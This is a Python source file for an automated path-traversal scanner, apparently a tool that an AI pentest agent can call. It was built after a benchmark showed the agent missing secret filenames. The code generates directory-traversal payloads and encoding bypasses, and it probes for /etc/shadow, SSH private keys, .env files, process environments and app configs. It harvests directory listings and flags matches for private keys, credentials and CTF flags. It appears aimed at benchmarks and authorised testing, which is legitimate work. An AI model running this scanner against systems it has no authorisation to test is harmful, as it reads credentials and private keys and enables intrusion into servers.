"""Deterministic path-traversal scanner (CWE-22).

Why this exists: the traversal benchmark scored 0 recall because the model used
the right technique (`?file=../...`) but never guessed the secret's FILENAME, and
in hivemind mode no exploit specialist even had a tool that could enumerate one.
So the guessing moves out of the model and into code:

  stage 1  listing probes   - "", ".", "../"*d (with/without trailing slash). If a
                              response looks like a directory listing, harvest the
                              names in it and try them FIRST (the only way to find
                              a file that is on no list).
  stage 2  plain ../        - built-in high-value names x depth 0..max_depth,
                              depth by depth (the common case).
  stage 3  bypass encodings - ..%2f, %2e%2e%2f, double-encoding, ....//, ..\\, ..;/
                              and absolute paths, but only for a few ANCHOR files
                              (passwd, win.ini, hosts) that prove the bypass works.

Everything runs inside a request budget and the output says what was skipped.
A response only counts if it differs from a random-token baseline (reusing
fuzz._calibrate/_is_noise, so a blanket-200/403 WAF can't fake hits), and it is
upgraded to a FILE READ only when a content signature matches that the baseline
did not already contain. Each hit prints a 300-char excerpt of its body, because
the only proof that counts is real file content in the tool output.
"""
from __future__ import annotations

import re
import secrets
import urllib.parse

import httpx

from c0mr4de.tools.base import Tool
from c0mr4de.tools.fuzz import _FILES, _calibrate, _is_noise

# --- built-in target files ----------------------------------------------------

_LINUX = ["etc/passwd", "etc/hosts", "etc/shadow", "proc/self/environ", "proc/self/cmdline",
          "root/.ssh/id_rsa", "root/.bash_history"]
_WINDOWS = ["windows/win.ini", "windows/system32/drivers/etc/hosts", "boot.ini"]
_APP = [".env", ".git/config", ".git/HEAD", "web.config", "wp-config.php", "config.php",
        "settings.py", "application.properties", "application.yml", "WEB-INF/web.xml",
        ".htpasswd", ".ssh/id_rsa", "id_rsa", "docker-compose.yml", "package.json",
        "app.py", "index.php", "flag.php"]

# Anchors are files that exist on (nearly) every host of that OS, so a hit on one
# proves an encoding bypass works even when the secret's name is unknown.
_ANCHORS = ["etc/passwd", "windows/win.ini", "etc/hosts"]
_ABSOLUTE = ["/etc/passwd", "/etc/hosts", "C:\\windows\\win.ini", "C:/windows/win.ini",
             "file:///etc/passwd"]

PLAIN = "../"
_ENCODINGS = ["..%2f", "%2e%2e%2f", "%252e%252e%252f", "....//", "..\\", "..;/"]

# --- content signatures -------------------------------------------------------
# (kind, regex, secret?)  secret=True kinds end the scan after the current step.
_SIGNATURES: list[tuple[str, re.Pattern, bool]] = [
    ("flag", re.compile(r"\b[A-Za-z0-9_]{2,16}\{[^}\s:;]{4,}\}"), True),   # ':' ';' excluded so CSS never matches
    ("private_key", re.compile(r"-----BEGIN (?:RSA |EC |DSA |OPENSSH |ENCRYPTED )?PRIVATE KEY-----"), True),
    ("env_secrets", re.compile(r"(?m)^(?:export\s+)?[A-Z0-9_]*(?:SECRET|PASSWORD|PASSWD|TOKEN|KEY|DATABASE_URL)"
                               r"[A-Z0-9_]*\s*=\s*\S"), True),
    ("passwd", re.compile(r"(?m)^root:[^:\n]*:0:0:"), False),
    ("win_ini", re.compile(r"(?mi)^\[(?:fonts|extensions|mci extensions)\]|for 16-bit app support"), False),
    ("hosts", re.compile(r"(?m)^\s*(?:127\.0\.0\.1|::1)\s+localhost"), False),
    ("git_config", re.compile(r"\[core\][^\[]*repositoryformatversion"), False),
    ("proc_environ", re.compile(r"(?:^|\x00)PATH=/[^\x00\n]*"), False),
    ("php_source", re.compile(r"<\?php"), False),
    ("web_config", re.compile(r"<configuration>|<web-app[\s>]"), False),
]
SECRET_KINDS = {k for k, _, s in _SIGNATURES if s}

_EXCERPT = 300
_MAX_DEPTH_CAP = 12
_MAX_REQUESTS_CAP = 2000


def signatures(body: str, baseline: str = "") -> list[str]:
    """Content signatures present in `body` but NOT in `baseline` (a reflected or
    template-supplied string is not a file read)."""
    out = []
    for kind, rx, _ in _SIGNATURES:
        if rx.search(body or "") and not rx.search(baseline or ""):
            out.append(kind)
    return out


# --- payload generation -------------------------------------------------------


def _parse_extra(extra) -> list[str]:
    if isinstance(extra, (list, tuple)):
        items = list(extra)
    else:
        items = re.split(r"[,\n]", extra or "")
    return [i.strip().lstrip("/") for i in items if i and i.strip()]


def names(extra_files=()) -> list[str]:
    """Ordered, de-duplicated target names: operator extras, fuzz._FILES, then OS
    anchors and app-config files."""
    seen, out = set(), []
    for n in [*_parse_extra(extra_files), *_FILES, *_LINUX, *_WINDOWS, *_APP]:
        if n not in seen:
            seen.add(n)
            out.append(n)
    return out


def _join(seq: str, depth: int, name: str) -> str:
    if seq.startswith("..\\"):
        name = name.replace("/", "\\")
    return seq * depth + name


def listing_payloads(max_depth: int) -> list[str]:
    out = ["", ".", "./"]
    for d in range(1, max_depth + 1):
        out += [PLAIN * d, (PLAIN * d).rstrip("/")]
    return out


def plain_steps(target_names: list[str], max_depth: int) -> list[tuple[str, list[str]]]:
    """Stage 2 as (step label, payloads), one step per depth."""
    return [(f"depth {d}", [_join(PLAIN, d, n) for n in target_names]) for d in range(0, max_depth + 1)]


def bypass_steps(max_depth: int) -> list[tuple[str, list[str]]]:
    """Stage 3: absolute anchors, then each encoding x anchors x depth."""
    steps = [("absolute", list(_ABSOLUTE))]
    for enc in _ENCODINGS:
        steps.append((enc, [_join(enc, d, a) for d in range(1, max_depth + 1) for a in _ANCHORS]))
    return steps


# --- directory listings -------------------------------------------------------

_HREF = re.compile(r"""<a\s[^>]*href\s*=\s*["']?([^"'\s>]+)""", re.I)
_LIST_LINE = re.compile(r"^[\w.\-]{1,100}/?$")


def harvest_listing(body: str) -> list[str]:
    """If `body` looks like a directory listing, return the FILE names in it
    (directories and navigation links are dropped). Handles Apache/nginx
    'Index of', Python http.server 'Directory listing for', any page of bare
    relative links, and a plain newline-separated list of names."""
    body = body or ""
    low = body.lower()
    names_: list[str] = []
    hrefs = _HREF.findall(body)
    is_index = "index of" in low or "directory listing for" in low
    rel = []
    for h in hrefs:
        h = urllib.parse.unquote(h.split("?")[0].split("#")[0])
        if not h or h.startswith(("/", "http:", "https:", "mailto:", "javascript:", "..", "#")) or "://" in h:
            continue
        rel.append(h)
    if is_index or (len(rel) >= 2 and len(rel) == len(hrefs)):
        names_ = [h for h in rel if not h.endswith("/")]
    elif "<" not in body:
        lines = [ln.strip() for ln in body.splitlines() if ln.strip()]
        if 2 <= len(lines) <= 500 and all(_LIST_LINE.match(ln) for ln in lines):
            names_ = [ln for ln in lines if not ln.endswith("/") and ln not in (".", "..")]
    seen, out = set(), []
    for n in names_:
        if n not in seen:
            seen.add(n)
            out.append(n)
    return out


def _listing_prefix(payload: str) -> str:
    """Where a listed name lives relative to the FUZZ point: '' / '.' -> '', '../..' -> '../../'."""
    if payload in ("", ".", "./"):
        return ""
    return payload if payload.endswith("/") else payload + "/"


# --- the scan -----------------------------------------------------------------


def _excerpt(body: str) -> str:
    text = (body or "").replace("\x00", " ").replace("\r", "")
    text = " | ".join(ln.strip() for ln in text.split("\n") if ln.strip())
    return text[:_EXCERPT] + ("..." if len(text) > _EXCERPT else "")


def _scan(client, make_url, max_depth: int = 6, max_requests: int = 400, extra_files=()) -> dict:
    """Core scan with an injected client (anything with .get(url) -> httpx.Response)
    and a make_url(payload) -> url function. Pure logic, testable without a socket."""
    max_depth = max(0, min(int(max_depth), _MAX_DEPTH_CAP))
    max_requests = max(10, min(int(max_requests), _MAX_REQUESTS_CAP))
    res = {"requests": 0, "hits": [], "listings": [], "skipped": {}, "stopped_early": None,
           "blanket": None, "budget": max_requests, "max_depth": max_depth}

    sigs, blanket = _calibrate(client, make_url)
    res["requests"] += 2
    res["blanket"] = blanket
    try:
        baseline = client.get(make_url(f"c0mr4de-{secrets.token_hex(8)}")).text
    except httpx.HTTPError:
        baseline = ""
    res["requests"] += 1

    tried: set[str] = set()

    def probe(payload: str, stage: str):
        """Returns the response body for a non-noise response, else None."""
        res["requests"] += 1
        try:
            r = client.get(make_url(payload))
        except httpx.HTTPError:
            return None
        body = r.text
        kinds = signatures(body, baseline)
        # A same-length soft-404 is noise - unless it carries a file signature the
        # baseline lacks (a short secret can be as long as the error page).
        if _is_noise(r.status_code, len(r.content), sigs) and not (kinds and r.status_code):
            return None
        res["hits"].append({"payload": payload, "status": r.status_code, "length": len(r.content),
                            "kinds": kinds, "stage": stage, "excerpt": _excerpt(body)})
        return body

    def run_step(stage: str, label: str, payloads: list[str]) -> bool:
        """Run one step inside the budget. Returns False when the budget ran out."""
        todo = [p for p in payloads if p not in tried]
        for i, p in enumerate(todo):
            if res["requests"] >= max_requests:
                res["skipped"][f"{stage}: {label}"] = len(todo) - i
                return False
            tried.add(p)
            body = probe(p, stage)
            if body is not None and stage == "listing":
                found = harvest_listing(body)
                if found:
                    res["listings"].append({"payload": p, "names": found})
        return True

    def secret_found() -> bool:
        return any(set(h["kinds"]) & SECRET_KINDS for h in res["hits"])

    target_names = names(extra_files)
    plan: list[tuple[str, str, list[str]]] = [("listing", "directory listings", listing_payloads(max_depth))]
    plan_rest = ([("plain", lbl, pl) for lbl, pl in plain_steps(target_names, max_depth)]
                 + [("bypass", lbl, pl) for lbl, pl in bypass_steps(max_depth)])

    out_of_budget = False
    for stage, label, payloads in plan:
        if not run_step(stage, label, payloads):
            out_of_budget = True
    # names harvested from listings go first, at the exact prefix they were listed under
    harvested = [_listing_prefix(l["payload"]) + n for l in res["listings"] for n in l["names"]]
    if harvested and not out_of_budget:
        if not run_step("harvest", "listed names", harvested):
            out_of_budget = True
    if secret_found():
        res["stopped_early"] = "listing"
    for stage, label, payloads in plan_rest:
        if res["stopped_early"]:
            res["skipped"][f"{stage}: {label}"] = len([p for p in payloads if p not in tried])
            continue
        if out_of_budget:
            res["skipped"][f"{stage}: {label}"] = len([p for p in payloads if p not in tried])
            continue
        if not run_step(stage, label, payloads):
            out_of_budget = True
        elif secret_found():
            res["stopped_early"] = f"{stage}: {label}"
    return res


def _format(res: dict, max_other: int = 15) -> str:
    reads = [h for h in res["hits"] if h["kinds"]]
    other = [h for h in res["hits"] if not h["kinds"]]
    out = [f"traversal_scan: {res['requests']} requests (budget {res['budget']}, depth 0..{res['max_depth']})."]
    if res["blanket"] is not None:
        out.append(f"WARNING: random nonexistent values also return HTTP {res['blanket']} - a catch-all/WAF. "
                   f"Responses matching that baseline are filtered out.")
    if res["stopped_early"]:
        out.append(f"Stopped early after '{res['stopped_early']}': a secret-class file (flag/key/credentials) was read.")
    for l in res["listings"]:
        out.append(f"DIRECTORY LISTING at FUZZ={l['payload']!r}: {', '.join(l['names'][:30])}")
    if reads:
        out.append("FILE READ (content signature matched, absent from the baseline):")
        for h in reads:
            out.append(f"  [{','.join(h['kinds'])}] FUZZ={h['payload']!r}  HTTP {h['status']}  len={h['length']}")
            out.append(f"      body: {h['excerpt']}")
    else:
        out.append("FILE READ: none confirmed by a content signature.")
    if other:
        out.append(f"Other responses that differ from the nothing-here baseline ({len(other)}; read the "
                   f"body - an unknown file has no signature):")
        for h in other[:max_other]:
            out.append(f"  FUZZ={h['payload']!r}  HTTP {h['status']}  len={h['length']}  body: {h['excerpt'][:120]}")
        if len(other) > max_other:
            out.append(f"  ... {len(other) - max_other} more")
    if res["skipped"]:
        out.append("Skipped (budget or early stop): "
                   + "; ".join(f"{k} ({n})" for k, n in res["skipped"].items()))
    if reads:
        out.append("NEXT: prove it with verify_finding(claim='path_traversal', url=<the URL with the payload>, "
                   "point=<param>, value=<payload>).")
    return "\n".join(out)


def traversal_scan(url_with_fuzz: str, max_depth: int = 6, max_requests: int = 400, extra_files: str = "") -> str:
    if "FUZZ" not in (url_with_fuzz or ""):
        return ("ERROR: put the literal token FUZZ where the file path goes, e.g. "
                "traversal_scan('http://t/view?file=FUZZ'). Do not add ../ yourself - the tool tries depths.")

    def make_url(payload: str) -> str:
        return url_with_fuzz.replace("FUZZ", payload)

    with httpx.Client(timeout=8, follow_redirects=False) as c:
        res = _scan(c, make_url, max_depth=max_depth, max_requests=max_requests, extra_files=extra_files)
    return _format(res)


TOOLS = [
    Tool(
        name="traversal_scan",
        description=(
            "Path traversal / arbitrary file read scanner (CWE-22). Put FUZZ where the file path goes "
            "(e.g. http://t/view?file=FUZZ) - do NOT add ../ yourself. It tries directory listings first "
            "(and reads names out of any listing), then a built-in list of high-value files (flag/secret "
            "files, /etc/passwd, win.ini, .env, .git/config, keys, app configs) at ../ depths 0..max_depth, "
            "then encoding bypasses (..%2f, %2e%2e%2f, %252e, ....//, ..\\, ..;/, absolute paths). Reports file "
            "reads with a body excerpt. extra_files: comma-separated names to add (e.g. ones you saw in the app)."
        ),
        parameters={
            "type": "object",
            "properties": {
                "url_with_fuzz": {"type": "string", "description": "URL with the literal token FUZZ at the path value"},
                "max_depth": {"type": "integer", "description": "max ../ depth to try (default 6)"},
                "max_requests": {"type": "integer", "description": "request budget (default 400)"},
                "extra_files": {"type": "string", "description": "comma-separated extra file names to try"},
            },
            "required": ["url_with_fuzz"],
        },
        fn=traversal_scan,
    ),
]
